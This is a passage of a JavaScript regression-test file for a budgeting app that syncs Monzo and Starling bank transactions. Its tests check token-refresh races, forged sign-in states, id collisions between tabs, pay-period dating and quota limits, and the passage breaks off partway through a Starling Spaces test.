  connectMonzo(G, {acc_00009main: "e-main"});
  const after = grow(G, "transactions"), hers = after.find(r => r.id === "t-pk-legacy");
  ok("R6: the partner's row is left exactly as it was", JSON.stringify(hers) === before, {before, hers});
  ok("R6: and the payer's payment comes in as his own", after.some(r => r.id === "bk-monzo-tx_tesco" && r.person === "ethan" && r.amount === 45.2 && !r.deleted));
}

{
  // R7: a property holds at most 9 KB. Lots of pots with long names and lots of holds waiting mustn't make the status
  // too big to save (which would stop every read from then on)
  freshMonzo(); NOW = RealDate.parse("2026-11-17T12:00:00Z");
  const pots0 = monzo.pots;
  monzo.pots = Array.from({length: 70}, (_, i) => ({id: "pot_0000" + String(i).padStart(12, "0"), name: "🏖️ Saving up for something rather far away, number " + i, balance: 100 * i, deleted: false}));
  monzo.txns = monzoData(planned).concat(Array.from({length: 120}, (_, i) => mtx("tx_r7hold" + i, B.addDays("2026-11-16", -(i % 30)), -(300 + i), {merchant: merchant("Hold " + i, "general"), category: "general", pending: true})));
  const G = bankEnv();
  const bytes = (v) => Buffer.byteLength(String(v), "utf8");
  const strict = (get) => () => { const st = get(); return Object.assign({}, st, {setProperty: (k, v) => { if (bytes(v) > 9 * 1024) throw new Error("Argument too large: value"); st.setProperty(k, v); }}); };
  G.c.PropertiesService = {getScriptProperties: strict(G.c.PropertiesService.getScriptProperties), getUserProperties: strict(G.c.PropertiesService.getUserProperties)};
  connectMonzo(G, {acc_00009main: "e-main"});
  const st = JSON.parse(G.env.props.BANK_STATUS_ethan);
  ok("R7: the status still saves, and the read went through", !st.lastError && st.fullDone && st.accounts.length === 71 && bytes(G.env.props.BANK_STATUS_ethan) <= 9 * 1024 && grow(G, "transactions").some(r => r.id === "bk-monzo-tx_tesco"), {err: st.lastError, n: (st.accounts || []).length, size: bytes(G.env.props.BANK_STATUS_ethan)});
  ok("R7: the newest holds are the ones still watched", Object.keys(st.pending || {}).length > 0 && !!st.pending.tx_r7hold0, Object.keys(st.pending || {}).length);
  monzo.pots = pots0;
}

{
  // R8: anyone can open the sign-in return address. A made-up state (the right shape) is turned away without taking the
  // bank lock, so a stream of them can't hold up the reads; a real one still works, once
  freshMonzo(); NOW = RealDate.parse("2026-11-17T12:00:00Z"); monzo.txns = monzoData(planned);
  const G = bankEnv(); let locks = 0;
  const L = G.c.LockService; G.c.LockService = Object.assign({}, L, {getUserLock: () => { const l = L.getUserLock(); return Object.assign({}, l, {tryLock: (ms) => { locks++; return l.tryLock(ms); }}); }});
  for (let i = 0; i < 5; i++) G.c.doGet({parameter: {code: "x", state: require("crypto").randomBytes(32).toString("hex")}});
  ok("R8: made-up states never take the lock", locks === 0, locks);
  connectMonzo(G);
  ok("R8: a real sign-in still connects", !!G.env.userProps.BANK_TOKEN_ethan && locks > 0);
}

{
  // R9: a connection that needs reconnecting shows Reconnect (Monzo) and Disconnect, not the first-time form (whose
  // Connect the sheet turns down while a connection is kept: "Disconnect Monzo first", with no way to do that)
  const app = fs.readFileSync(path.join(__dirname, "../app.js"), "utf8");
  const src = app.slice(app.indexOf("SCREENS.bank = function () {"), app.indexOf("// new payments from the bank"));
  const render = (bank, personBank) => {
    const ctx = {SCREENS: {}, S: {bank: bank, cfg: {u: "https://script.google.com/macros/s/X/exec"}, ui: {}}, B: {accountsOf: () => [{id: "e-main", name: "Main"}], mainOf: () => "e-main", accName: (d, id) => id, nice: (x) => x},
      demoOn: () => false, person: () => ({bank: personBank}), card: (h) => "<div class=card>" + h + "</div>", esc: (x) => String(x), bankRefresh: () => {}, db: () => ({}), me: () => "ethan",
      M: (n) => "£" + n, ago: () => "now", reviewRows: () => [], unplacedRows: () => [], infoBtn: () => "", bankName: () => bank.provider === "starling" ? "Starling" : "Monzo"};
    vm.createContext(ctx); vm.runInContext(src, ctx); return ctx.SCREENS.bank();
  };
  const base = {connected: false, needsReconnect: true, needsSetup: false, accounts: [{extId: "acc_1", name: "Current", kind: "main", mappedTo: "e-main"}], lastError: "Monzo needs reconnecting"};
  const mz = render(Object.assign({provider: "monzo"}, base), "Monzo"), sl = render(Object.assign({provider: "starling"}, base), "Starling");
  ok("R9: Monzo needing reconnecting offers Reconnect and Disconnect, not the first-time form", /data-a="bankmonzo2"/.test(mz) && /data-a="bankoff"/.test(mz) && !/id="mzSecret"/.test(mz), mz.slice(0, 200));
  ok("R9: Starling needing reconnecting offers Disconnect, not a token box that can't be used", /data-a="bankoff"/.test(sl) && !/id="stTok"/.test(sl), sl.slice(0, 200));
  ok("R9: never connected still shows the first-time form", /id="mzSecret"/.test(render({provider: "", connected: false, needsReconnect: false, needsSetup: true, accounts: []}, "Monzo")));
}

{
  // R12: the partner's made-up payment between them only hides a payment the bank says went to them, and that's told
  // by their id (set in the sheet), not their name, which they can change to the name of whoever the payer paid
  freshMonzo(); NOW = RealDate.parse("2026-11-17T12:00:00Z"); monzo.txns = monzoData(planned);
  const G = bankEnv();
  const ren = G.call({key: G.kS, ops: [{op: "put", table: "people", row: {id: "sophie", name: "Sam Smith"}}, {op: "put", table: "settlements", row: {id: "set-fake2", date: "2026-11-06", from: "ethan", to: "sophie", amount: 20, note: "paid back"}}]});
  connectMonzo(G, {acc_00009main: "e-main"});
  ok("R12: renaming herself after the person he paid doesn't let her made-up one hide his payment", ren.applied.length === 2 && grow(G, "transactions").some(r => r.id === "bk-monzo-tx_friend" && !r.deleted), ren);
}

{
  // R10: Check now and the 15-minute read refreshing the same token at once (they aren't sure to share a lock): the one
  // whose refresh Monzo turns down (each refresh token works once) waits for the other's new token rather than marking
  // a working connection as needing reconnecting
  freshMonzo(); NOW = RealDate.parse("2026-11-17T12:00:00Z"); monzo.txns = monzoData(planned);
  const G = bankEnv(); connectMonzo(G, {acc_00009main: "e-main"});
  const tok = JSON.parse(G.env.userProps.BANK_TOKEN_ethan); tok.expiresAt = NOW - 1000; G.env.userProps.BANK_TOKEN_ethan = JSON.stringify(tok);
  // the other read: its refresh has already been used up at Monzo, and it saves the new token a moment later
  const other = JSON.parse(monzoRoute("post", "https://api.monzo.com/oauth2/token", {payload: {grant_type: "refresh_token", client_id: CLIENT_ID, client_secret: SECRET.clientSecret, refresh_token: tok.refresh}}).body);
  const sleep0 = G.c.Utilities.sleep;
  G.c.Utilities.sleep = () => { const t = JSON.parse(G.env.userProps.BANK_TOKEN_ethan); t.access = other.access_token; t.refresh = other.refresh_token; t.expiresAt = NOW + 6 * 3600000; t.refreshedAt = NOW; G.env.userProps.BANK_TOKEN_ethan = JSON.stringify(t); G.c.Utilities.sleep = sleep0; };
  NOW += 60000; const r = G.call({key: G.kE, action: "bank.syncNow"}), st = JSON.parse(G.env.props.BANK_STATUS_ethan);
  ok("R10: the read goes on with the other's new token and the connection stays fine", r.ok && !st.needsReconnect && JSON.parse(G.env.userProps.BANK_TOKEN_ethan).refresh === other.refresh_token, {r, st: {nr: st.needsReconnect, err: st.lastError}});
  G.c.Utilities.sleep = sleep0;
}

{
  // R11: a read that was using the old connection when you connected again fails, but that says nothing about the new
  // connection, which isn't marked as needing reconnecting
  freshMonzo(); NOW = RealDate.parse("2026-11-17T12:00:00Z"); monzo.txns = monzoData(planned);
  const G = bankEnv(); connectMonzo(G, {acc_00009main: "e-main"});
  const tok = JSON.parse(G.env.userProps.BANK_TOKEN_ethan); tok.expiresAt = NOW - 1000; G.env.userProps.BANK_TOKEN_ethan = JSON.stringify(tok);
  const fetch0 = G.c.UrlFetchApp.fetch, fresh = {provider: "monzo", conn: "new-connection-0000000000000000", access: "acc-NEW", refresh: "ref-NEW", expiresAt: NOW + 6 * 3600000, issuedAt: NOW, approvedAt: NOW, userId: "user_00009ETHAN"};
  G.c.UrlFetchApp.fetch = (url, params) => { const out = fetch0(url, params); if (/oauth2\/token/.test(url) && params.payload && params.payload.grant_type === "refresh_token") { G.env.userProps.BANK_TOKEN_ethan = JSON.stringify(fresh); G.env.props.BANK_STATUS_ethan = JSON.stringify({provider: "monzo", accounts: [], lastSync: 0, lastError: "", fullDone: true}); } return out; };
  NOW += 60000; const r = G.call({key: G.kE, action: "bank.syncNow"}), st = JSON.parse(G.env.props.BANK_STATUS_ethan);
  ok("R11: the old read stops, and the new connection isn't marked as needing reconnecting", !r.ok && !st.needsReconnect && JSON.parse(G.env.userProps.BANK_TOKEN_ethan).conn === fresh.conn, {r, st});
  G.c.UrlFetchApp.fetch = fetch0;
}

{
  // T1: an id names one thing whatever its tab. The partner can't make a split (or goal, transfer, loan) called after
  // the payer's main account, which made the bank feed skip every one of his payments, nor an income called after his
  // private bill, which made the bank's "the bill came to £61.23" hers to see and change
  freshMonzo(); NOW = RealDate.parse("2026-11-17T12:00:00Z");
  monzo.txns = [mtx("tx_energy", "2026-11-10", -6123, {counterparty: {name: "ENERGY CO"}, category: "bills"})];
  const G = bankEnv(t => { t.bills.push({id: "e-energy", person: "ethan", name: "Energy", amount: 50, account: "e-main", unit: "month", on: "10", start: "2026-11-01", variable: true}); });
  connectMonzo(G, {acc_00009main: "e-main"});
  ok("T1: the bank's amount for his private bill is saved", grow(G, "exceptions").some(x => x.id === "x-e-energy-2026-11-10-bank-ethan" && x.amount === 61.23));
  const plant = G.call({key: G.kS, ops: [
    {op: "put", table: "splits", row: {id: "e-main", name: "Ours", shares: "sophie:1"}},
    {op: "put", table: "goals", row: {id: "e-bills", owners: "sophie", name: "Mine", target: 10}},
    {op: "put", table: "transfers", row: {id: "e-food", from: "sophie", to: "ethan", name: "x", amount: 1, unit: "once", start: "2030-01-01"}},
    {op: "put", table: "income", row: {id: "e-energy", person: "sophie", name: "x", amount: 1, account: "s-main", unit: "once", start: "2030-01-01"}},
    {op: "put", table: "budgets", row: {id: "e-pay", person: "sophie", name: "x", amount: 1, mode: "oneoff"}},
    {op: "put", table: "splits", row: {id: "split-new-1", name: "Thirds", shares: "ethan:2, sophie:1"}}
  ]});
  ok("T1: a new row can't take an id another tab uses (her own new split still saves; the refusal looks like any other)", plant.applied.length === 1 && plant.applied[0].id === "split-new-1" && plant.rejected.length === 5 && plant.rejected.every(x => /^You can.t change that/.test(x.error) && x.retry === false), plant);
  const seen = G.call({key: G.kS, full: true});
  ok("T1: the partner still can't see the bank's amount for his private bill", !seen.rows.exceptions.some(x => /e-energy/.test(x.id)), seen.rows.exceptions);
  monzo.txns.push(mtx("tx_boots", "2026-11-16", -1234, {merchant: merchant("Boots", "shopping"), category: "shopping"}));
  NOW += 60000; const sn = G.call({key: G.kE, action: "bank.syncNow"});
  ok("T1: and his next payment still comes in", sn.ok && grow(G, "transactions").some(r => r.id === "bk-monzo-tx_boots" && r.account === "e-main"), sn);
}
{
  // T1b: an id already in two tabs (only by typing into the sheet) belongs to nobody: its changes can't be seen or made
  // by either of you, and the bank feed doesn't make one for it; and an account another tab's row shares an id with
  // still takes the bank's payments
  freshMonzo(); NOW = RealDate.parse("2026-11-17T12:00:00Z");
  monzo.txns = [mtx("tx_energy", "2026-11-10", -6123, {counterparty: {name: "ENERGY CO"}, category: "bills"})];
  const G = bankEnv(t => {
    t.bills.push({id: "e-energy", person: "ethan", name: "Energy", amount: 50, account: "e-main", unit: "month", on: "10", start: "2026-11-01", variable: true});
    t.income.push({id: "e-energy", person: "sophie", name: "x", amount: 1, account: "s-main", unit: "once", start: "2030-01-01"});
    t.exceptions.push({id: "x-e-energy-2026-12-10-skip", item: "e-energy", date: "2026-12-10", action: "skip"});
    t.splits.push({id: "e-main", name: "Typed in", shares: "sophie:1"});
  });
  connectMonzo(G, {acc_00009main: "e-main"});
  monzo.txns.push(mtx("tx_boots", "2026-11-12", -1234, {merchant: merchant("Boots", "shopping"), category: "shopping"}));
  NOW += 60000; G.call({key: G.kE, action: "bank.syncNow"});
  const so = G.call({key: G.kS, full: true}), ed = G.call({key: G.kS, ops: [{op: "put", table: "exceptions", row: {id: "x-e-energy-2026-12-10-skip", item: "e-energy", date: "2026-12-10", action: "amount", amount: 5}}]});
  ok("T1b: an item id in two tabs: its changes are nobody's to see or make", !so.rows.exceptions.some(x => /e-energy/.test(x.id)) && ed.rejected.length === 1 && ed.applied.length === 0, {ex: so.rows.exceptions, ed});
  ok("T1b: and the bank doesn't make one for it", !grow(G, "exceptions").some(x => x.id === "x-e-energy-2026-11-10-bank-ethan"));
  ok("T1b: an account sharing its id with another tab's row still takes the bank's payments", grow(G, "transactions").some(r => r.id === "bk-monzo-tx_boots" && r.account === "e-main") && grow(G, "valuations").some(v => v.id === "bk-acc_00009main-2026-11-17"), grow(G, "transactions").map(r => r.id));
}

{
  // T1c: a bill paid a day before it was planned is moved to the day it went out, so the balance the bank gives (which
  // already has it taken off) doesn't have it taken off again the next day and the pot doesn't look short; once only,
  // and not across a payday (that period's moves would change)
  freshMonzo(); NOW = RealDate.parse("2026-11-27T20:00:00Z");
  monzo.txns = [mtx("tx_voxi", "2026-11-27", -1200, {counterparty: {name: "VOXI"}, category: "bills"}), mtx("tx_gym", "2026-11-25", -2700, {counterparty: {name: "GYM CO"}, category: "bills"})];
  const G = bankEnv(t => {
    t.bills.push({id: "e-voxi2", person: "ethan", name: "VOXI phone", amount: 12, account: "e-main", unit: "month", on: "28", start: "2026-11-01"});
    t.bills.push({id: "e-gym2", person: "ethan", name: "Gym", amount: 27, account: "e-main", unit: "month", on: "26", start: "2026-11-01"});
  });
  connectMonzo(G, {acc_00009main: "e-main"});
  const mv = () => grow(G, "exceptions").filter(x => /bankday/.test(x.id));
  ok("T1c: the bill paid a day early is moved to that day", mv().length === 1 && mv()[0].id === "x-e-voxi2-2026-11-28-bankday-ethan" && mv()[0].action === "move" && mv()[0].newDate === "2026-11-27" && mv()[0].date === "2026-11-28", mv());
  ok("T1c: and it's still the bill, not a payment", !grow(G, "transactions").some(r => r.id === "bk-monzo-tx_voxi" || r.id === "bk-monzo-tx_gym"), grow(G, "transactions").map(r => r.id));
  G.c.CACHE_ = {}; const db = B.load(G.c.allTables_(), "2026-11-27");
  ok("T1c: the engine has it on the day it went out", B.occurrences(db, db.byId["e-voxi2"], "2026-11-01", "2026-12-01").map(o => o.date).join() === "2026-11-27", B.occurrences(db, db.byId["e-voxi2"], "2026-11-01", "2026-12-01"));
  ok("T1c: one paid the day before payday (another pay period) isn't moved", !mv().some(x => /e-gym2/.test(x.id)));
  // the Payments out list needs to know which planned bills the bank saw go out, even when nothing about them changed
  const pm = () => grow(G, "exceptions").filter(x => /bankpaid/.test(x.id));
  ok("T1c: a planned bill the bank saw go out is marked paid on its date (once)", pm().some(x => x.id === "x-e-voxi2-2026-11-28-bankpaid-ethan" && x.action === "paid" && x.date === "2026-11-28") && pm().filter(x => /e-voxi2/.test(x.id)).length === 1, pm());
  ok("T1c: and the engine says so", (() => { const d2 = B.load(G.c.allTables_(), "2026-11-27"), o = B.occurrencesAll(d2, d2.byId["e-voxi2"], "2026-11-01", "2026-12-01")[0]; return o.paid === true && o.via === "bank"; })());
  NOW += 20 * 60000; const n0 = grow(G, "exceptions").length, r2 = G.call({key: G.kE, action: "bank.syncNow"});
  ok("T1c: a later read finds the same bill and changes nothing", r2.ok && grow(G, "exceptions").length === n0 && mv().length === 1 && !grow(G, "transactions").some(r => r.id === "bk-monzo-tx_voxi"), {r2, ex: mv()});
}

{
  // T1d: pay that comes in the day before payday starts the new pay period that day: the pay's day is moved, payday's
  // moves into the pots that same morning are payday's (not left asking again), and the next read changes nothing.
  // Pay on its own day, or late, isn't moved.
  const early = (day) => {
    // connected the day before, so the pay and that morning's moves come in one ordinary read
    freshMonzo(); NOW = RealDate.parse("2026-10-27T12:00:00Z");
    const all = monzoData(planned);
    monzo.txns = all.filter(t => t.created < "2026-10-28");
    const G = bankEnv(); connectMonzo(G, {acc_00009main: "e-main", pot_bills: "e-bills", pot_food: "e-food"});
    NOW = RealDate.parse(day + "T12:00:00Z");
    all.filter(t => /tx_pay|tx_pot/.test(t.id)).forEach(t => monzo.txns.push(Object.assign({}, t, {created: t.created.replace("2026-10-29", day), settled: t.settled.replace("2026-10-29", day)})));
    G.c.bankPoll();
    return G;
  };
  let G = early("2026-10-28");
  const bd = () => grow(G, "exceptions").filter(x => /bankday/.test(x.id) && x.deleted !== true);
  ok("T1d: pay a day early is moved to that day", bd().length === 1 && bd()[0].id === "x-e-pay-2026-10-29-bankday-ethan" && bd()[0].newDate === "2026-10-28", bd());
  G.c.CACHE_ = {}; let db = B.load(G.c.allTables_(), "2026-10-28");
  ok("T1d: and the new pay period starts that day", B.periodAt(db, "ethan", "2026-10-28").start === "2026-10-28", B.periodAt(db, "ethan", "2026-10-28"));
  const keys = () => grow(G, "moves").filter(m => /tx_pot/.test(m.id)).map(m => m.key).sort().join();
  ok("T1d: that morning's moves into the pots are payday's", keys() === "pay:2026-10-28:e-bills,pay:2026-10-28:e-food", keys());
  const pdLeft = () => { G.c.CACHE_ = {}; const d = B.load(G.c.allTables_(), "2026-10-28"); return B.todo(d, "ethan", "2026-10-28").filter(x => x.payday && (x.to === "e-bills" || x.to === "e-food")).length; };
  ok("T1d: so payday doesn't ask for them again", pdLeft() === 0, pdLeft());
  NOW += 15 * 60000; const n0 = grow(G, "exceptions").length; G.c.bankPoll();
  ok("T1d: the next read changes nothing", grow(G, "exceptions").length === n0 && bd().length === 1 && keys() === "pay:2026-10-28:e-bills,pay:2026-10-28:e-food" && pdLeft() === 0, {ex: bd(), keys: keys()});
  G = early("2026-10-29");
  ok("T1d: pay on its own day isn't moved", !grow(G, "exceptions").some(x => /bankday/.test(x.id)));
  G = early("2026-10-30");
  ok("T1d: nor pay that comes in late", !grow(G, "exceptions").some(x => /bankday/.test(x.id)));
}

{
  // T2: Peckish (which both of you see) posting a shop for the payer, at any amount near a payment somewhere else: the
  // shop isn't linked to it, so Peckish never learns that payment's amount and it isn't hidden under the food shop.
  // A shop that names the same shop is still linked.
  freshMonzo(); NOW = RealDate.parse("2026-11-17T12:00:00Z");
  monzo.txns = [mtx("tx_old", "2026-11-01", -100, {merchant: merchant("Coffee Place", "eating_out"), category: "eating_out"})];
  const G = bankEnv(); connectMonzo(G, {acc_00009main: "e-main"});
  const link = G.call({key: G.kE, action: "app.link", app: "peckish"}).link, pk = JSON.parse(Buffer.from(link.split("#connect=")[1], "base64url").toString()).k;
  const shop = (id, date, amount, note) => ({op: "put", table: "transactions", row: {id: id, date: date, person: "ethan", amount: amount, budget: "e-food-b", account: "", split: "", note: note, source: "peckish"}});
  const put = G.call({key: pk, ops: [shop("t-pk-probe1", "2026-11-12", 20, "Tesco (Peckish)"), shop("t-pk-real1", "2026-11-14", 40, "Aldi (Peckish)")]});
  monzo.txns.push(mtx("tx_pharm", "2026-11-13", -1650, {merchant: merchant("Boots Pharmacy", "personal_care"), category: "personal_care"}), mtx("tx_aldi", "2026-11-14", -4312, {merchant: merchant("ALDI STORES 123", "groceries"), category: "groceries"}));
  NOW += 60000; G.call({key: G.kE, action: "bank.syncNow"});
  const seen = G.call({key: pk}).rows.transactions, probe = seen.find(r => r.id === "t-pk-probe1"), real = seen.find(r => r.id === "t-pk-real1");
  ok("T2: the shops were saved", put.applied.length === 2, put);
  ok("T2: a Peckish shop naming another shop doesn't take over a payment somewhere else", probe && probe.amount === 20 && !grow(G, "transactions").find(r => r.id === "t-pk-probe1").bankId, probe);
  ok("T2: that payment comes in as itself", grow(G, "transactions").some(r => r.id === "bk-monzo-tx_pharm" && r.note === "Boots Pharmacy" && r.amount === 16.5));
  ok("T2: a shop that names the same shop is still linked, at the bank's amount", real && real.amount === 43.12 && grow(G, "transactions").find(r => r.id === "t-pk-real1").bankId === "tx_aldi" && !grow(G, "transactions").some(r => r.id === "bk-monzo-tx_aldi"), real);
}

{
  // T3: a big payment from the partner just before payday isn't taken for the pay (it used to be, being first)
  freshMonzo(); NOW = RealDate.parse("2026-11-17T12:00:00Z");
  monzo.txns = monzoData(planned).concat([mtx("tx_sophie_big", "2026-10-27", 150000, {counterparty: {name: "SOPHIE D"}, category: "transfers"})]);
  const G = bankEnv(); connectMonzo(G, {acc_00009main: "e-main"});
  const px = grow(G, "exceptions").find(x => x.id === "x-e-pay-2026-10-29-bank-ethan");
  ok("T3: the pay is the pay, not the partner's payment two days before", px && px.amount === 2390, px);
}

{
  // T4: a hold from the first day a read goes back to, earlier that day than the read starts, isn't taken off as
  // vanished (the read never looked at that part of the day)
  freshMonzo(); NOW = RealDate.parse("2026-11-16T12:00:00Z");
  monzo.txns = monzoData(planned).concat([mtx("tx_oldhold", "2026-10-13", -4000, {merchant: merchant("Hotel Stay", "holidays"), category: "holidays", pending: true, time: "09:00:00"})]);
  const G = bankEnv(); connectMonzo(G, {acc_00009main: "e-main"});
  const had = grow(G, "transactions").find(r => r.id === "bk-monzo-tx_oldhold");
  NOW = RealDate.parse("2026-11-17T12:00:00Z"); G.call({key: G.kE, action: "bank.syncNow"});
  const now = grow(G, "transactions").find(r => r.id === "bk-monzo-tx_oldhold");
  ok("T4: a hold the read didn't cover isn't taken off", had && !had.deleted && now && !now.deleted, {had, now});
}

{
  // T5: disconnected and connected again while a read was going (the phone's Check now and the 15-minute read aren't
  // sure to share a lock): the old read doesn't mark the new connection approved, or save what it read
  freshMonzo(); NOW = RealDate.parse("2026-11-17T12:00:00Z"); monzo.txns = monzoData(planned);
  const G = bankEnv(); connectMonzo(G, {acc_00009main: "e-main"});
  monzo.txns.push(mtx("tx_during", "2026-11-17", -999, {merchant: merchant("Corner Shop", "groceries"), category: "groceries"}));
  const fetch0 = G.c.UrlFetchApp.fetch, fresh = {provider: "monzo", conn: "new-connection-1111111111111111", access: "acc-NEW", refresh: "ref-NEW", expiresAt: NOW + 6 * 3600000, issuedAt: NOW, approvedAt: 0, userId: "user_00009ETHAN"};
  const waitSt = {provider: "monzo", waiting: true, firstUntil: NOW + 20 * 60000, fullDone: false, accounts: [], lastSync: 0, lastError: ""};
  G.c.UrlFetchApp.fetch = (url, params) => { const out = fetch0(url, params); if (/\/transactions\?/.test(url) && !G.env.userProps.BANK_TOKEN_ethan.includes(fresh.conn)) { G.env.userProps.BANK_TOKEN_ethan = JSON.stringify(fresh); G.env.props.BANK_STATUS_ethan = JSON.stringify(waitSt); } return out; };
  NOW += 60000; const r = G.call({key: G.kE, action: "bank.syncNow"}); G.c.UrlFetchApp.fetch = fetch0;
  const st = JSON.parse(G.env.props.BANK_STATUS_ethan), tk = JSON.parse(G.env.userProps.BANK_TOKEN_ethan);
  ok("T5: the new connection still waits for its approval", !r.ok && st.waiting === true && st.fullDone === false && !st.lastSync && tk.approvedAt === 0 && tk.conn === fresh.conn, {r, st, a: tk.approvedAt});
  ok("T5: and the old read's payments weren't saved", !grow(G, "transactions").some(x => x.id === "bk-monzo-tx_during"));
}

{
  // T6: a first import that keeps failing part-way stops being tried every minute after a few goes (each try is trigger
  // time from the owner's daily allowance); the 15-minute read carries on with it
  const big = []; for (let i = 0; i < 1000; i++) big.push(mtx("tx_big" + String(i).padStart(4, "0"), B.addDays("2024-01-01", i), -(100 + i), {merchant: merchant("Corner Shop", "general"), category: "general"}));
  freshMonzo(); NOW = RealDate.parse("2026-11-17T12:00:00Z"); monzo.txns = big.concat(monzoData(planned)); monzo.pageDelay = 30000;
  const G = bankEnv(); connectMonzo(G); monzo.pageDelay = 0;
  const minute = () => G.env.triggers.some(t => t.getHandlerFunction() === "bankPendingImports");
  ok("T6: the first part came in and the rest waits", JSON.parse(G.env.props.BANK_STATUS_ethan).cursor && minute());
  const fetch0 = G.c.UrlFetchApp.fetch;
  G.c.UrlFetchApp.fetch = (url, params) => /\/transactions\?/.test(url) ? {getResponseCode: () => 500, getContentText: () => "{}", getHeaders: () => ({})} : fetch0(url, params);
  const left = []; for (let i = 0; i < 4; i++) { NOW += 60000; G.c.bankPendingImports(); left.push(minute()); }
  ok("T6: after three failed minutes it stops running every minute", JSON.stringify(left) === JSON.stringify([true, true, false, false]), left);
  G.c.UrlFetchApp.fetch = fetch0; NOW += 15 * 60000; G.c.bankPoll();
  const st = JSON.parse(G.env.props.BANK_STATUS_ethan);
  ok("T6: the 15-minute read finishes it", st.fullDone && !st.cursor && !st.minuteFails && grow(G, "transactions").filter(r => /^bk-monzo-tx_big/.test(r.id)).length === 1000, {fullDone: st.fullDone, cursor: st.cursor, mf: st.minuteFails});
}

{
  // T7: a Starling euro account isn't read (its amounts would be taken as pounds)
  NOW = RealDate.parse("2026-11-17T12:00:00Z");
  const acc0 = starling.accounts; starling.accounts = acc0.concat([{accountUid: "sacc-eur", accountType: "ADDITIONAL", defaultCategory: "scat-eur", currency: "EUR", createdAt: "2026-06-01T09:00:00.000Z", name: "Euros"}]);
  const G = bankEnv(), r = G.call({key: G.kS, action: "bank.starling.setToken", token: SECRET.starling}), st = G.call({key: G.kS, action: "bank.status"}).bank;
  ok("T7: only the pound accounts are read", r.ok && !r.note && !st.accounts.some(a => a.extId === "sacc-eur") && st.accounts.some(a => a.extId === "sacc-0001") && !reqs.some(q => /sacc-eur/.test(q.url)), {r, accts: st.accounts.map(a => a.extId)});
  starling.accounts = acc0;
}

{
  // T8: changing the bank details over and over can't use up the owner's emails (100 a day, the Sunday emails need
  // them too): the first few are sent, the last of them saying so
  const G = bankEnv();
  for (let i = 0; i < 12; i++) G.call({key: G.kS, action: "bank.monzo.setClient", clientId: "oauth2client_000SOPH" + i, clientSecret: "mnzconf.sophie" + i});
  ok("T8: at most five notices in a few hours", G.env.mail.length === 5 && /won't be emailed/.test(G.env.mail[4].body) && !/won't be emailed/.test(G.env.mail[0].body), G.env.mail.length);
}

{
  // T9: the sign-in page, which anyone can open, turns away made-up states without reading any properties (each read
  // is from the owner's daily allowance, which every Budgie request needs); a real sign-in still connects
  freshMonzo(); NOW = RealDate.parse("2026-11-17T12:00:00Z"); monzo.txns = monzoData(planned);
  const G = bankEnv(); let reads = 0;
  G.call({key: G.kE, action: "bank.monzo.setClient", clientId: CLIENT_ID, clientSecret: SECRET.clientSecret});
  const real = new URL(G.call({key: G.kE, action: "bank.monzo.authUrl"}).url).searchParams.get("state");
  const ps0 = G.c.PropertiesService, count = (store) => new Proxy(store, {get: (t, k) => (/^getPropert/.test(k) && reads++, t[k])});
  G.c.PropertiesService = {getScriptProperties: () => count(ps0.getScriptProperties()), getUserProperties: () => count(ps0.getUserProperties())};
  const pages = []; for (let i = 0; i < 20; i++) pages.push(G.c.doGet({parameter: {code: "x", state: require("crypto").randomBytes(32).toString("hex")}}).getContent());
  ok("T9: made-up states are turned away without a property read", reads === 0 && pages.every(h => /expired or didn't come from Budgie/.test(h)), reads);
  G.c.PropertiesService = ps0;
  ok("T9: a real sign-in still connects", /Budgie is connected to Monzo/.test(G.c.doGet({parameter: {code: SECRET.code, state: real}}).getContent()));
}

{
  // T10: a mapping setting with an odd name (typed on the phone, say) doesn't break the status or the reads
  freshMonzo(); NOW = RealDate.parse("2026-11-17T12:00:00Z"); monzo.txns = monzoData(planned);
  const G = bankEnv(); connectMonzo(G, {acc_00009main: "e-main"});
  G.call({key: G.kE, ops: [{op: "put", table: "settings", row: {id: "ethan:bank.map.hasOwnProperty", person: "ethan", key: "bank.map.hasOwnProperty", value: "e-main"}}]});
  monzo.txns.push(mtx("tx_odd", "2026-11-17", -321, {merchant: merchant("Corner Shop", "groceries"), category: "groceries"}));
  NOW += 60000; const st = G.call({key: G.kE, action: "bank.status"}), sn = G.call({key: G.kE, action: "bank.syncNow"});
  ok("T10: an odd mapping name doesn't break the status or the next read", st.ok && sn.ok && grow(G, "transactions").some(r => r.id === "bk-monzo-tx_odd"), {st: st.error, sn});
}

// ================= round 6 review =================
{
  // U1: a spending Space has its own feed, and Starling lists a move to or from it there too. Only the main account's
  // side is the move: the Space's side is neither a payment (that would count it twice) nor money in (where a top-up
  // the size of the pay could be taken for the pay). A Space Budgie can't see (no savings-goal:read box) is the same.
  NOW = RealDate.parse("2026-11-30T12:00:00Z");
  const feed0 = starling.feed.slice();
  starling.identity[SECRET.starlingSpaces] = ["account-list:read", "balance:read", "transaction:read", "savings-goal:read", "space:read"];
  starling.feed.push(
    sfi("sfi-u1-tofun", "2026-11-26", 190000, "OUT", {source: "INTERNAL_TRANSFER", counterPartyType: "CATEGORY", counterPartyUid: "scat-fun", counterPartyName: "Fun money"}),
    sfi("sfi-u1-funin", "2026-11-26", 190000, "IN", {categoryUid: "scat-fun", source: "INTERNAL_TRANSFER", counterPartyType: "CATEGORY", counterPartyUid: "scat-0001", counterPartyName: "Personal"}),
    sfi("sfi-u1-pay", "2026-11-27", 210000, "IN", {source: "FASTER_PAYMENTS_IN", counterPartyType: "PAYEE", counterPartyName: "EMPLOYER LTD"}),
    sfi("sfi-u1-funout", "2026-11-28", 1000, "OUT", {categoryUid: "scat-fun", source: "INTERNAL_TRANSFER", counterPartyType: "CATEGORY", counterPartyUid: "scat-0001", counterPartyName: "Personal"}),
    sfi("sfi-u1-back", "2026-11-28", 1000, "IN", {source: "INTERNAL_TRANSFER", counterPartyType: "CATEGORY", counterPartyUid: "space-fun", counterPartyName: "Fun money"}),
    sfi("sfi-u1-hidden", "2026-11-29", 4000, "OUT", {source: "INTERNAL_TRANSFER", counterPartyType: "CATEGORY", counterPartyUid: "goal-unseen", counterPartyName: "Holiday"}),
    sfi("sfi-u1-hiddenback", "2026-11-29", 200000, "IN", {source: "INTERNAL_TRANSFER", counterPartyType: "CATEGORY", counterPartyUid: "goal-unseen", counterPartyName: "Holiday"})
  );
  const G = bankEnv();
  ok("U1: connected", G.call({key: G.kS, action: "bank.starling.setToken", token: SECRET.starlingSpaces}).ok);
  G.call({key: G.kS, action: "bank.map", extId: "space-fun", account: "s-rent"}); NOW += 60000; G.call({key: G.kS, action: "bank.syncNow"});
  const tx = grow(G, "transactions").filter(r => /sfi-u1-/.test(r.id)), mv = grow(G, "moves").filter(r => /sfi-u1-/.test(r.id));
